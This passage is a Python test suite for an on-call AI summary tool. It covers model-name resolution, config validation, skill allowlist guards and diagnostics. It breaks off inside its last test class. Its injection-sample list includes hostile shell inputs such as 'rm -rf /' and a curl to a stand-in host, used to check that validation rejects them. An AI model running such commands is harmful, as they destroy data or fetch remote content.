"""模型可配置的隔离验收测试（仅模型范围，不执行真实推理、不联网）。

优先级规则（以本轮冻结实现为准）：
    既有 CLI --model 显式传参（合法非空）> config.local.json 的 ai_model > 项目内置默认。
    - 缺字段：老配置兼容，回落项目默认值（允许）。
    - 空字符串 / 纯空白 / 非字符串 / 命令注入文本：必须明确 fail，不静默 fallback。
    - 不假设任何新的模型环境变量（基线无 env 覆盖；模型只走 JSON + CLI）。

默认值仅在 project_config 一处保留 "DeepSeek V4.1 Flash"；oncall_ai_summary、
watch_and_run、startup_diag 均从同一权威读取源解析模型名。

隔离边界：
    - 本地 fake CLI（subprocess 桩），不调用真实 doubao 推理；
    - 临时 config JSON 放在项目内临时目录，缓存用后 clear；
    - 不读 keychain、不开 GUI、不打真实工单/电话；不修改凭证与业务 state。
"""
import argparse
import importlib
import json
import os
import sys
import tempfile
import types
import unittest
from contextlib import nullcontext
from pathlib import Path
from unittest.mock import Mock, patch

import project_config as cfg
import oncall_ai_summary as ai
import startup_diag as diag

# 命令注入 / 非法形态样本（这些值必须在配置校验阶段被拒绝，不能进入 argv）。
INJECTION_SAMPLES = [
    "; rm -rf /",
    "$(curl evil.example)",
    "`id`",
    "a\nb",
    "x|y",
    "x&y",
    "x;y",
    "'x'",
    '"x"',
]
NON_STRING_SAMPLES = [123, ["a"], {"k": "v"}, True, None]
VALID_MODEL = "DeepSeek V4.1 Flash"


class ModelConfigFixture:
    """临时 config JSON（项目内目录）+ 环境隔离 + 配置缓存清理的通用夹具。"""

    def setUp(self):
        scratch = cfg.ROOT / ".glata-model-test"
        scratch.mkdir(exist_ok=True)
        self.tmp = tempfile.mkdtemp(prefix="glata-model-", dir=str(scratch))
        self.root = Path(self.tmp)
        self.path = self.root / "config.json"
        self.env = patch.dict(os.environ, {"GLATA_CONFIG_FILE": str(self.path)}, clear=True)
        self.env.start()
        cfg.load_local.cache_clear()

    def tearDown(self):
        cfg.load_local.cache_clear()
        self.env.stop()
        import shutil
        shutil.rmtree(self.tmp, ignore_errors=True)
        scratch = cfg.ROOT / ".glata-model-test"
        try:
            scratch.rmdir()
        except OSError:
            pass

    def write(self, data):
        self.path.write_text(json.dumps(data, ensure_ascii=False), encoding="utf-8")
        cfg.load_local.cache_clear()


class ModelResolutionTests(ModelConfigFixture, unittest.TestCase):
    """配置输入分级：有效 / 缺字段默认 / 空 / 非字符串 / 注入文本。"""

    def test_valid_model_read_from_config(self):
        self.write({"ai_model": "Seed Lite-7B v1.2"})
        self.assertEqual(cfg.get_ai_model(), "Seed Lite-7B v1.2")

    def test_missing_field_falls_back_to_project_default(self):
        self.write({})
        self.assertEqual(cfg.get_ai_model(), cfg.DEFAULT_AI_MODEL)

    def test_empty_string_model_fails_without_fallback(self):
        self.write({"ai_model": ""})
        with self.assertRaises(ValueError):
            cfg.get_ai_model()

    def test_whitespace_only_model_fails(self):
        self.write({"ai_model": "   "})
        with self.assertRaises(ValueError):
            cfg.get_ai_model()

    def test_non_string_model_types_fail(self):
        for value in NON_STRING_SAMPLES:
            self.write({"ai_model": value})
            with self.assertRaises(ValueError):
                cfg.get_ai_model()

    def test_injection_text_rejected(self):
        for sample in INJECTION_SAMPLES:
            self.write({"ai_model": sample})
            with self.assertRaises(ValueError):
                cfg.get_ai_model()
            self.assertFalse(cfg.is_valid_model_name(sample))

    def test_reasonable_model_names_pass_validation(self):
        for name in ("DeepSeek V4.1 Flash", "seed-lite-7b", "gpt-4o/mini",
                     "model_v1:tag", "Qwen2.5-72B"):
            self.assertTrue(cfg.is_valid_model_name(name), name)


class DaysAndSkillsTests(ModelConfigFixture, unittest.TestCase):
    """告警窗口天数与技能清单 accessor：缺省默认、非法 fail、fail-closed 语义。"""

    def test_days_missing_returns_default(self):
        self.write({})
        self.assertEqual(cfg.get_alert_history_days(), cfg.DEFAULT_ALERT_HISTORY_DAYS)

    def test_days_valid_value_passes(self):
        self.write({"alert_history_days": 7})
        self.assertEqual(cfg.get_alert_history_days(), 7)

    def test_days_out_of_range_and_non_integer_fail(self):
        for bad in (0, -1, 31, "3", 3.5, True, None):
            self.write({"alert_history_days": bad})
            with self.assertRaises(ValueError):
                cfg.get_alert_history_days()

    def test_skills_missing_or_null_is_unset(self):
        self.write({})
        self.assertIsNone(cfg.get_allowed_skills())
        self.write({"allowed_skills": None})
        self.assertIsNone(cfg.get_allowed_skills())

    def test_empty_list_is_deny_all_not_open_all(self):
        self.write({"allowed_skills": []})
        self.assertEqual(cfg.get_allowed_skills(), [])

    def test_non_empty_skill_descriptor_normalized(self):
        self.write({"allowed_skills": [{
            "name": "switch-mcp", "purpose": "站点交换机只读核对",
            "allowed_actions": ["lookup", "display"], "mode": "read_only"}]})
        skills = cfg.get_allowed_skills()
        self.assertEqual(len(skills), 1)
        self.assertEqual(skills[0]["allowed_actions"], ["lookup", "display"])

    def test_unknown_action_or_bad_name_rejected(self):
        self.write({"allowed_skills": [{
            "name": "switch-mcp", "allowed_actions": ["system-view"]}]})
        with self.assertRaises(ValueError):
            cfg.get_allowed_skills()
        self.write({"allowed_skills": [{"name": "Bad Name!", "allowed_actions": []}]})
        with self.assertRaises(ValueError):
            cfg.get_allowed_skills()

    def test_skills_are_not_enforced_by_runtime(self):
        # 事实常量：当前无服务端强门禁；清单仅配置/预览与文字边界，不得宣称强制隔离。
        self.assertFalse(cfg.SKILLS_ENFORCED)

    def test_policy_three_states_execution_support_fields(self):
        self.write({})
        p = cfg.get_skill_execution_policy()
        self.assertEqual(p["state"], "legacy")
        self.assertFalse(p["execution_supported"])
        self.assertTrue(p["ai_execution_allowed"])
        self.write({"allowed_skills": []})
        p = cfg.get_skill_execution_policy()
        self.assertEqual(p["state"], "deny_all")
        self.assertFalse(p["execution_supported"])
        self.assertFalse(p["ai_execution_allowed"])
        self.write({"allowed_skills": [{
            "name": "switch-mcp", "purpose": "只读核对",
            "allowed_actions": ["lookup"], "mode": "read_only"}]})
        p = cfg.get_skill_execution_policy()
        self.assertEqual(p["state"], "requested")
        self.assertFalse(p["execution_supported"])
        self.assertFalse(p["ai_execution_allowed"])

    def test_read_write_purpose_actions_and_name_strictly_validated(self):
        base = {"name": "switch-mcp", "purpose": "站点交换机只读核对",
                "allowed_actions": ["lookup"], "mode": "read_only"}
        bad_modes = [dict(base, mode="read_write")]
        bad_purpose = [dict(base, purpose=123), dict(base, purpose=""),
                       dict(base, purpose="a\t\nb"), dict(base, purpose="x" * 129)]
        bad_actions = [dict(base, allowed_actions=[]),
                       dict(base, allowed_actions=["lookup", "lookup"]),
                       dict(base, allowed_actions=["exec"])]
        bad_names = [dict(base, name="switch-mcp-other"), dict(base, name="../switch")]
        for payload in bad_modes + bad_purpose + bad_actions + bad_names:
            self.write({"allowed_skills": [payload]})
            with self.assertRaises(ValueError):
                cfg.get_allowed_skills()

    def test_days_explicit_null_empty_zero_rejected(self):
        for bad in (None, "", 0):
            self.write({"alert_history_days": bad})
            with self.assertRaises(ValueError):
                cfg.get_alert_history_days()

    def test_model_override_wins_and_validated(self):
        self.write({"ai_model": "Config Model"})
        self.assertEqual(cfg.get_ai_model(override="CLI Model"), "CLI Model")
        with self.assertRaises(ValueError):
            cfg.get_ai_model(override="a;b")
        self.assertEqual(cfg.get_ai_model(), "Config Model")


class SingleSourceTests(ModelConfigFixture, unittest.TestCase):
    """默认常量唯一来源在 project_config；消费方不各自硬编码默认。"""

    def test_summary_default_equals_project_default(self):
        self.write({})
        cfg.load_local.cache_clear()
        importlib.reload(ai)
        # 进程内 ai.MODEL 于启动时解析；重载后应与权威默认一致。
        self.assertEqual(ai.MODEL, cfg.DEFAULT_AI_MODEL)

    def test_diag_default_alias_equals_project_constant(self):
        self.assertEqual(diag.DEFAULT_MODEL, cfg.DEFAULT_AI_MODEL)

    def test_watch_imports_authoritative_resolver(self):
        import watch_and_run as watch
        self.assertIs(watch.get_ai_model, cfg.get_ai_model)


class DiagModelCheckTests(ModelConfigFixture, unittest.TestCase):
    """startup_diag 目标模型与摘要同一解析源；目录不含该模型明确 fail，不回退默认。"""

    def test_invalid_model_config_fails_code3_without_fallback(self):
        self.write({"ai_model": "a;b"})
        with patch.object(diag, "_doubao_bin", return_value="doubao"), \
             patch.object(diag.os.path, "isfile", return_value=True):
            r = diag.check_doubao_model()
        self.assertEqual(r.status, "fail")
        self.assertEqual(r.exit_code, diag.EXIT_MODEL)
        self.assertIn("ai_model", r.detail)

    def test_catalog_uses_resolved_config_model(self):
        model = "Resolved Model X"
        self.write({"ai_model": model})

        def fake_run(cmd, timeout=20):
            if "auth" in cmd:
                return types_run(0, "登录成功", "")
            return types_run(0, model + "\n", "")

        with patch.object(diag, "_doubao_bin", return_value="doubao"), \
             patch.object(diag.os.path, "isfile", return_value=True), \
             patch.object(diag, "_run", side_effect=fake_run), \
             patch.object(diag, "INFERENCE_HEALTH", False), \
             patch.object(diag, "_last_ai_failures", return_value=[]):
            r = diag.check_doubao_model()
        self.assertEqual(r.exit_code, diag.EXIT_OK)
        self.assertEqual(r.status, "warn")

    def test_catalog_missing_resolved_model_still_fail(self):
        model = "Resolved Model X"
        self.write({"ai_model": model})
        with patch.object(diag, "_doubao_bin", return_value="doubao"), \
             patch.object(diag.os.path, "isfile", return_value=True), \
             patch.object(diag, "_run", side_effect=lambda cmd, timeout=20: types_run(
                 0, "其他模型\n", "" if "auth" not in cmd else "登录成功")), \
             patch.object(diag, "_last_ai_failures", return_value=[]):
            r = diag.check_doubao_model()
        self.assertEqual(r.exit_code, diag.EXIT_MODEL)
        self.assertIn(model, r.detail)


class PriorityCliTests(ModelConfigFixture, unittest.TestCase):
    """CLI --model 显式非空优先于 JSON ai_model；无 flag 回落 JSON/默认；非法 CLI 名解析阶段退出。"""

    def _drive_main(self, argv):
        captured = {}

        def fake_analyze(args, t0, runner, chat_id, chat_name, key, ticket):
            captured["model"] = args.model
            return 0

        cfg.load_local.cache_clear()
        importlib.reload(ai)
        patches = [
            patch.object(ai.core, "LarkRunner", Mock()),
            patch.object(ai, "resolve_target",
                         return_value=("oc_test", "值班号", "key_test",
                                        {"ticket_no": "IT-1", "transfer_time": None})),
            patch.object(ai, "task_key", return_value="ai_test"),
            patch.object(ai, "task_lock", lambda *a, **k: nullcontext()),
            patch.object(ai, "completed_report", return_value=None),
            patch.object(ai, "analyze", side_effect=fake_analyze),
            patch.object(ai, "record_completed", Mock()),
            patch.object(ai.core, "log", Mock()),
        ]
        for p in patches:
            p.start()
        try:
            with patch.object(sys, "argv", argv):
                rc = ai.main()
            return rc, captured
        finally:
            for p in reversed(patches):
                p.stop()

    def test_cli_explicit_overrides_json_model(self):
        self.write({"ai_model": "Json Model"})
        rc, captured = self._drive_main(["oncall_ai_summary.py", "--model", "Cli Model"])
        self.assertEqual(rc, 0)
        self.assertEqual(captured["model"], "Cli Model")

    def test_no_flag_uses_json_model_at_runtime(self):
        self.write({"ai_model": "Json Model"})
        rc, captured = self._drive_main(["oncall_ai_summary.py"])
        self.assertEqual(rc, 0)
        self.assertEqual(captured["model"], "Json Model")
        self.assertEqual(ai.MODEL, "Json Model")

    def test_no_flag_and_missing_json_uses_default(self):
        self.write({})
        rc, captured = self._drive_main(["oncall_ai_summary.py"])
        self.assertEqual(rc, 0)
        self.assertEqual(captured["model"], cfg.DEFAULT_AI_MODEL)

    def test_invalid_cli_model_exits_before_analyze(self):
        self.write({"ai_model": "Json Model"})
        cfg.load_local.cache_clear()
        importlib.reload(ai)
        with patch.object(ai, "analyze") as analyze, \
             patch.object(ai.core, "LarkRunner", Mock()), \
             patch.object(ai.core, "log", Mock()), \
             patch.object(sys, "argv", ["oncall_ai_summary.py", "--model", ";bad"]):
            with self.assertRaises(SystemExit) as exc:
                ai.main()
            self.assertEqual(exc.exception.code, 2)
        analyze.assert_not_called()


class DoubaoArgvTests(ModelConfigFixture, unittest.TestCase):
    """实际构造的 doubao argv：--model 为独立 list 元素，不做 shell 拼接。"""

    def _invoke_analyze(self, model):
        captured = {}

        def fake_run_doubao(cmd, timeout, key):
            captured["cmd"] = cmd
            return types.SimpleNamespace(returncode=0, stdout='{"type":"result","content":"ok"}',
                                          stderr="")

        args = argparse.Namespace(
            model=model, dry_run=False, no_session=True, no_ocr=True, limit=0,
            since=None, page_size=50, task_key=None, raw=False, timeout=30)

        patches = [
            patch.object(ai, "load_stage2_messages", return_value=[]),
            patch.object(ai.core, "fetch_chat_messages", return_value=[]),
            patch.object(ai, "render_chat", return_value="聊天记录"),
            patch.object(ai, "load_sessions", return_value={}),
            patch.object(ai, "session_state", return_value=(None, False)),
            patch.object(ai, "run_doubao", side_effect=fake_run_doubao),
            patch.object(ai.core, "ONCALL_DIR", str(self.root)),
            patch.object(ai.core, "log", Mock()),
        ]
        for p in patches:
            p.start()
        old_history = ai.history_mod
        ai.history_mod = None
        try:
            ai.analyze(args, 0.0, Mock(), "oc_x", "name", "key", {})
            return captured["cmd"]
        finally:
            ai.history_mod = old_history
            for p in reversed(patches):
                p.stop()

    def test_model_carried_as_separate_argv_element(self):
        cmd = self._invoke_analyze("Custom Model/X")
        self.assertIn("--model", cmd)
        idx = cmd.index("--model")
        self.assertEqual(cmd[idx + 1], "Custom Model/X")
        self.assertIn("-p", cmd)
        self.assertIn("--permission-mode", cmd)
        self.assertTrue(all(isinstance(x, str) for x in cmd))

    def test_argv_not_shell_joined(self):
        cmd = self._invoke_analyze("Custom Model")
        self.assertEqual(cmd[0], ai.DOUBAO_BIN)
        joined = " ".join(cmd)
        self.assertNotIn("Custom Model --model", joined)
        self.assertNotIn("--model Custom Model; ", joined)


class WatchForwardTests(unittest.TestCase):
    """watch_and_run 把解析后的模型名作为独立参数转发给摘要脚本。"""

    def test_forwards_resolved_model_to_summary_script(self):
        import watch_and_run as watch

        captured = {}

        class FakePopen:
            def __init__(self, cmd, **kwargs):
                captured["cmd"] = cmd
                self.pid = 1

        log_dir = tempfile.mkdtemp(prefix="glata-model-watch-", dir=str(cfg.ROOT))
        args = argparse.Namespace(model="Forwarded Model", limit=0, no_ocr=False,
                                   no_session=False, timeout=120)
        try:
            with patch.object(watch.subprocess, "Popen", FakePopen), \
                 patch.object(watch, "LOG_DIR", log_dir), \
                 patch.object(watch.os, "makedirs", Mock()):
                job = watch.start_ai_job("oc_x", args, since=None, analysis_key=None)
            job["fh"].close()
        finally:
            import shutil
            shutil.rmtree(log_dir, ignore_errors=True)

        cmd = captured["cmd"]
        self.assertIn("--model", cmd)
        self.assertEqual(cmd[cmd.index("--model") + 1], "Forwarded Model")
        self.assertIn(watch.AI_SCRIPT, cmd)


class DiagConfigValidationTests(ModelConfigFixture, unittest.TestCase):
    """diag 配置门禁复用中央 accessor：非法 days/skills 在配置层 fail，不静默放宽。"""

    def _valid(self, **extra):
        data = {
            "chat_id": "oc_fixture0000000000000000000000",
            "target_user_name": "测试本人",
            "target_user_id": "ou_fixture0000000000000000000000",
            "target_user_ids": ["ou_fixture0000000000000000000000"],
        }
        data.update(extra)
        return data

    def test_invalid_history_days_fails_diag_config_gate(self):
        self.write(self._valid(alert_history_days=0))
        check = diag.check_config()
        self.assertEqual(check.exit_code, diag.EXIT_CONFIG)
        self.assertEqual(check.status, "fail")

    def test_invalid_skills_fails_diag_config_gate(self):
        self.write(self._valid(allowed_skills="not-a-list"))
        check = diag.check_config()
        self.assertEqual(check.exit_code, diag.EXIT_CONFIG)
        self.assertEqual(check.status, "fail")

    def test_valid_days_and_skills_pass_config_gate(self):
        self.write(self._valid(
            alert_history_days=7,
            allowed_skills=[{"name": "switch-mcp", "purpose": "只读核对",
                             "allowed_actions": ["lookup"], "mode": "read_only"}]))
        check = diag.check_config()
        self.assertEqual(check.exit_code, diag.EXIT_OK)


class RuntimeHistoryGateTests(ModelConfigFixture, unittest.TestCase):
    """analyze 运行时真实接 helper gate：blocked 阻止落盘；approved 落盘；检索下推 start/end。"""

    def _drive_analyze(self, answer, alert_result, runner=None, fetch_alert=True):
        captured = {}

        def fake_run(cmd, timeout, key):
            captured["cmd"] = cmd
            return types.SimpleNamespace(returncode=0, stdout=answer, stderr="")

        args = argparse.Namespace(
            model="M", dry_run=False, no_session=True, no_ocr=True, limit=0,
            since=None, page_size=50, task_key=None, raw=False, timeout=30)
        patches = [
            patch.object(ai, "load_stage2_messages", return_value=[]),
            patch.object(ai.core, "fetch_chat_messages", return_value=[]),
            patch.object(ai, "render_chat", return_value="聊天记录"),
            patch.object(ai, "load_sessions", return_value={}),
            patch.object(ai, "session_state", return_value=(None, False)),
            patch.object(ai, "run_doubao", side_effect=fake_run),
            patch.object(ai.core, "ONCALL_DIR", str(self.root)),
            patch.object(ai.core, "log", Mock()),
            patch.object(ai, "ALERT_REFERENCE_CHAT_ID", "oc_alert_fixture0000000000000000"),
        ]
        if fetch_alert:
            patches.append(patch.object(ai, "_fetch_alert_references",
                                         return_value=("", alert_result)))
        for p in patches:
            p.start()
        old_history = ai.history_mod
        ai.history_mod = None
        try:
            rc = ai.analyze(args, 0.0, runner or Mock(), "oc_x", "值班号",
                            "key", {"ticket_no": "IT-1"})
            return rc, captured
        finally:
            ai.history_mod = old_history
            for p in reversed(patches):
                p.stop()

    def _summary_path(self):
        return self.root / "key_summary.md"

    def test_blocked_reference_prevents_summary_persist(self):
        result = ai.ahw.ReferenceResult(
            accepted=[],
            rejected=[{"message_id": "om_rej1", "reason": "not_directly_relevant"}])
        rc, _ = self._drive_analyze("结论：[alert-ref:om_rej1] 相关。", result)
        self.assertEqual(rc, 11)
        self.assertFalse(self._summary_path().exists())

    def test_approved_reference_summary_is_persisted(self):
        result = ai.ahw.ReferenceResult(
            accepted=[{"message_id": "om_acc1"}], rejected=[])
        rc, _ = self._drive_analyze("结论：[alert-ref:om_acc1] 已核对。", result)
        self.assertEqual(rc, 0)
        self.assertTrue(self._summary_path().exists())
        self.assertIn("om_acc1", self._summary_path().read_text(encoding="utf-8"))

    def test_report_labels_incomplete_alert_query(self):
        result = ai.ahw.ReferenceResult(incomplete_reason="synthetic timeout")
        rc, _ = self._drive_analyze("plain conclusion", result)
        self.assertEqual(rc, 0)
        self.assertIn("查询未查全，不能据此判断窗口内无告警", self._summary_path().read_text())

    def test_retrieval_pushes_start_end_to_cli(self):
        self.write({"alert_history_days": 7})
        calls = []

        class FakeRunner:
            def call(self, cmd, *, timeout):
                calls.append(list(cmd))
                return {"data": {"messages": [], "has_more": False}}

        with patch.object(ai, "ALERT_REFERENCE_CHAT_ID", "oc_alert_fixture0000000000000000"):
            block, result = ai._fetch_alert_references(
                FakeRunner(), "oc_x", "聊天记录", {"ticket_no": "IT-1"}, 7, now=0.0)
        self.assertIsNotNone(result)
        alert_cmd = next(c for c in calls if any("chat-messages-list" in x for x in c))
        self.assertIn("--start", alert_cmd)
        self.assertIn("--end", alert_cmd)

    def test_analyze_passes_resolved_days_into_fetch(self):
        self.write({"alert_history_days": 7})
        captured = {}

        def fake_fetch(runner, chat_id, chat_text, ticket, days, now=None):
            captured["days"] = days
            return "", None

        args = argparse.Namespace(
            model="M", dry_run=False, no_session=True, no_ocr=True, limit=0,
            since=None, page_size=50, task_key=None, raw=False, timeout=30)
        patches = [
            patch.object(ai, "load_stage2_messages", return_value=[]),
            patch.object(ai.core, "fetch_chat_messages", return_value=[]),
            patch.object(ai, "render_chat", return_value="聊天记录"),
            patch.object(ai, "load_sessions", return_value={}),
            patch.object(ai, "session_state", return_value=(None, False)),
            patch.object(ai, "run_doubao",
                         side_effect=lambda *a, **k: types.SimpleNamespace(
                             returncode=0, stdout="plain 结论。", stderr="")),
            patch.object(ai.core, "ONCALL_DIR", str(self.root)),
            patch.object(ai.core, "log", Mock()),
            patch.object(ai, "_fetch_alert_references", side_effect=fake_fetch),
        ]
        for p in patches:
            p.start()
        old_history = ai.history_mod
        ai.history_mod = None
        try:
            rc = ai.analyze(args, 0.0, Mock(), "oc_x", "值班号", "key",
                            {"ticket_no": "IT-1"})
        finally:
            ai.history_mod = old_history
            for p in reversed(patches):
                p.stop()
        self.assertEqual(rc, 0)
        self.assertEqual(captured["days"], 7)


class EmptyPoolGateTests(unittest.TestCase):
    """空 ReferenceResult（fetch 不可读 / 无召回）的 helper 层判定：未知告警引用与
    告警群链接必须拒绝；本单自己的裸消息 ID / 墙钟时间与非告警群链接不误伤。

    这里只验 helper 纯函数行为；运行时 None 结果补空池跑 gate 的链路见
    ResultNoneRuntimeGateTests。
    """

    ALERT_CHAT = "oc_alert_fixture0000000000000000"

    def _gate(self, text):
        return ai.ahw.gate_summary(text, ai.ahw.ReferenceResult(),
                                   alert_chat_id=self.ALERT_CHAT,
                                   section_heading="告警参考来源")

    def test_unknown_alert_ref_in_empty_pool_blocked(self):
        gate = self._gate("## 五、告警参考来源\n[alert-ref:om_nope] 相关。")
        self.assertFalse(gate["ok"])
        self.assertTrue(any(b["reason"] == "not_in_context" for b in gate["blocked"]))

    def test_unknown_alert_group_link_blocked(self):
        gate = self._gate(
            "## 五、告警参考来源\n告警链接：https://example.cn/%s/om_nope" % self.ALERT_CHAT)
        self.assertFalse(gate["ok"])
        self.assertTrue(any(b["reason"] == "not_in_context" for b in gate["blocked"]))

    def test_own_message_id_time_and_other_link_not_flagged(self):
        gate = self._gate(
            "本单 om_own123 于 2026-11-24 10:00:00+08:00 反馈；"
            "公网参考 https://blog.example.cn/topic-x")
        self.assertTrue(gate["ok"], gate["blocked"])
        self.assertEqual(gate["blocked"], [])


class SkillRuntimeGuardTests(ModelConfigFixture, unittest.TestCase):
    """[] / requested / 非法描述符必须在 spawn 外部 CLI 之前 fail-closed。

    断言：不创建 runner、不解析 target、不进入 analyze、
    不调用 run_doubao、不写 session、不产生 summary 落盘。
    """

    def _drive_main(self, skill_value):
        captured = {}
        if skill_value is not None:
            self.write({"allowed_skills": skill_value})
        else:
            self.write({})
        cfg.load_local.cache_clear()
        importlib.reload(ai)

        def fake_analyze(*a, **k):
            captured["analyze"] = True
            return 0

        patches = [
            patch.object(ai.core, "LarkRunner",
                         Mock(side_effect=AssertionError("runner 不应在守卫前被实例化"))),
            patch.object(ai, "resolve_target",
                         Mock(side_effect=AssertionError("target 不应在守卫前被解析"))),
            patch.object(ai, "task_key", return_value="ai_test"),
            patch.object(ai, "task_lock", lambda *a, **k: nullcontext()),
            patch.object(ai, "completed_report", return_value=None),
            patch.object(ai, "analyze", side_effect=fake_analyze),
            patch.object(ai, "save_sessions",
                         Mock(side_effect=AssertionError("守卫前不应写 session"))),
            patch.object(ai, "record_completed", Mock()),
            patch.object(ai.core, "log", Mock()),
        ]
        for p in patches:
            p.start()
        try:
            with patch.object(ai, "run_doubao") as run_doubao, \
                 patch.object(sys, "argv", ["oncall_ai_summary.py"]):
                rc = ai.main()
            return rc, captured, run_doubao
        finally:
            for p in reversed(patches):
                p.stop()

    def test_deny_all_does_not_spawn_external_call(self):
        rc, captured, run_doubao = self._drive_main([])
        self.assertEqual(rc, 12)
        self.assertNotIn("analyze", captured)
        run_doubao.assert_not_called()
        self.assertFalse((self.root / "key_summary.md").exists())

    def test_requested_does_not_spawn_external_call(self):
        rc, captured, run_doubao = self._drive_main([{
            "name": "switch-mcp", "purpose": "只读核对",
            "allowed_actions": ["lookup"], "mode": "read_only"}])
        self.assertEqual(rc, 12)
        self.assertNotIn("analyze", captured)
        run_doubao.assert_not_called()
        self.assertFalse((self.root / "key_summary.md").exists())

    def test_invalid_skill_config_fails_code1_without_external_call(self):
        # 配置层非法技能描述符：解析即拒绝，不创建 runner、不进入 AI 链路。
        rc, captured, run_doubao = self._drive_main([{
            "name": "switch-mcp", "purpose": 123,
            "allowed_actions": ["lookup"], "mode": "read_only"}])
        self.assertEqual(rc, 1)
        self.assertNotIn("analyze", captured)
        run_doubao.assert_not_called()


class ResultNoneRuntimeGateTests(ModelConfigFixture, unittest.TestCase):
    """fetch 失败返回 None 时，未知告警引用仍必须被拒；本单 times/ID 不受影响。"""

    def _drive_analyze(self, answer):
        captured = {}

        def fake_run(cmd, timeout, key):
            captured["cmd"] = cmd
            return types.SimpleNamespace(returncode=0, stdout=answer, stderr="")

        args = argparse.Namespace(
            model="M", dry_run=False, no_session=True, no_ocr=True, limit=0,
            since=None, page_size=50, task_key=None, raw=False, timeout=30)
        patches = [
            patch.object(ai, "load_stage2_messages", return_value=[]),
            patch.object(ai.core, "fetch_chat_messages", return_value=[]),
            patch.object(ai, "render_chat", return_value="聊天记录"),
            patch.object(ai, "load_sessions", return_value={}),
            patch.object(ai, "session_state", return_value=(None, False)),
            patch.object(ai, "run_doubao", side_effect=fake_run),
            patch.object(ai.core, "ONCALL_DIR", str(self.root)),
            patch.object(ai.core, "log", Mock()),
            patch.object(ai, "ALERT_REFERENCE_CHAT_ID", self.ALERT_CHAT),
            patch.object(ai, "_fetch_alert_references", return_value=("（暂不可读）", None)),
        ]
        for p in patches:
            p.start()
        old_history = ai.history_mod
        ai.history_mod = None
        try:
            rc = ai.analyze(args, 0.0, Mock(), "oc_x", "值班号", "key",
                            {"ticket_no": "IT-1"})
            return rc, captured
        finally:
            ai.history_mod = old_history
            for p in reversed(patches):
                p.stop()

    ALERT_CHAT = "oc_alert_fixture0000000000000000"

    def test_none_result_blocks_unknown_alert_ref(self):
        rc, _ = self._drive_analyze("结论：[alert-ref:om_nope] 相关。")
        self.assertEqual(rc, 11)
        self.assertFalse((self.root / "key_summary.md").exists())

    def test_none_result_blocks_unknown_alert_group_link(self):
        ans = "## 五、告警参考来源\n告警链接：https://example.cn/%s/om_nope" % self.ALERT_CHAT
        rc, _ = self._drive_analyze(ans)
        self.assertEqual(rc, 11)
        self.assertFalse((self.root / "key_summary.md").exists())


class T0FixedWindowTests(ModelConfigFixture, unittest.TestCase):
    """滚动窗口必须以本次运行 t0 固定 [start, t0]，不随调用时刻漂移。"""

    def test_window_end_uses_fixed_now(self):
        fixed_t0 = 1_700_000_000.0
        captured = {}

        class FakeRunner:
            def call(self, cmd, *, timeout):
                return {"data": {"messages": [], "has_more": False}}

        original_build_window = ai.ahw.build_window

        def fake_build_window(chat_id, days=None, now=None, **k):
            captured["now"] = now
            return original_build_window(chat_id, days=days, now=now)

        with patch.object(ai, "ALERT_REFERENCE_CHAT_ID", "oc_alert_fixture0000000000000000"), \
             patch.object(ai.ahw, "build_window", side_effect=fake_build_window):
            ai._fetch_alert_references(FakeRunner(), "oc_x", "聊天记录",
                                       {"ticket_no": "IT-1"}, 7, now=fixed_t0)
        self.assertEqual(captured["now"], fixed_t0)

    def test_analyze_passes_runtime_t0_into_fetch_now(self):
        # 链路：analyze 运行时 t0 必须作为 now 传入 fetch，而不是在 fetch 内另取 time.time()。
        fixed_t0 = 1_700_000_000.0
        captured = {}

        def fake_fetch(runner, chat_id, chat_text, ticket, days, now=None):
            captured["now"] = now
            return "", ai.ahw.ReferenceResult()

        args = argparse.Namespace(
            model="M", dry_run=True, no_session=True, no_ocr=True, limit=0,
            since=None, page_size=50, task_key=None, raw=False, timeout=30)
        patches = [
            patch.object(ai, "load_stage2_messages", return_value=[]),
            patch.object(ai.core, "fetch_chat_messages", return_value=[]),
            patch.object(ai, "render_chat", return_value="聊天记录"),
            patch.object(ai.prompt_builder, "build_prompt", return_value="prompt"),
            patch.object(ai.core, "ONCALL_DIR", str(self.root)),
            patch.object(ai.core, "log", Mock()),
            patch.object(ai, "_fetch_alert_references", side_effect=fake_fetch),
        ]
        for p in patches:
            p.start()
        old_history = ai.history_mod
        ai.history_mod = None
        try:
            ai.analyze(args, fixed_t0, Mock(), "oc_x", "值班号", "key",
                       {"ticket_no": "IT-1"})
        finally:
            ai.history_mod = old_history
            for p in reversed(patches):
                p.stop()
        self.assertEqual(captured["now"], fixed_t0)

    def test_window_range_anchored_to_fixed_now(self):
        fixed = 1_700_000_000.0
        window = ai.ahw.build_window("oc_x", days=3, now=fixed)
        self.assertEqual(window.end_epoch, fixed)
        self.assertEqual(window.start_epoch, fixed - 3 * 86400)


class DiagSkillGuardTests(ModelConfigFixture, unittest.TestCase):
    """diag 技能策略预检：legacy 保留旧 AI；deny_all / requested 在模型/登录探测前 fail-closed。"""

    def test_legacy_allows_existing_ai_chain(self):
        self.write({})
        r = diag.check_skill_policy()
        self.assertEqual(r.exit_code, diag.EXIT_OK)
        self.assertIn(r.status, ("ok", "warn"))

    def test_deny_all_fails_with_skill_code_before_model_probe(self):
        self.write({"allowed_skills": []})
        r = diag.check_skill_policy()
        self.assertEqual(r.exit_code, diag.EXIT_SKILL)
        self.assertEqual(r.status, "fail")

    def test_requested_fails_with_skill_code_before_model_probe(self):
        self.write({"allowed_skills": [{
            "name": "switch-mcp", "purpose": "站点交换机只读核对",
            "allowed_actions": ["lookup"], "mode": "read_only"}]})
        r = diag.check_skill_policy()
        self.assertEqual(r.exit_code, diag.EXIT_SKILL)
        self.assertEqual(r.status, "fail")

    def test_skill_failure_short_circuits_before_doubao_model_check(self):
        # 编排顺序：skill 预检 fail 后必须直接返回，不进入 check_doubao_model 探测。
        self.write({"allowed_skills": []})
        ok = diag.Check("前置", "ok", "", diag.EXIT_OK)
        with patch.object(diag, "check_config", return_value=ok), \
             patch.object(diag, "check_deps", return_value=ok), \
             patch.object(diag, "check_lark_identity", return_value=ok), \
             patch.object(diag, "check_doubao_model", Mock()) as model_check:
            code, _ = diag.run_preflight()
        self.assertEqual(code, diag.EXIT_SKILL)
        model_check.assert_not_called()


class MissingHelperGuardTests(ModelConfigFixture, unittest.TestCase):
    """alert_history_window 缺失时，main 必须非零退出，不创建 runner/不取票/不调 CLI。"""

    def test_missing_ahw_returns_13_without_external_call(self):
        self.write({})
        cfg.load_local.cache_clear()
        importlib.reload(ai)
        patches = [
            patch.object(ai.core, "LarkRunner",
                         Mock(side_effect=AssertionError("runner 不应在守卫前实例化"))),
            patch.object(ai, "resolve_target",
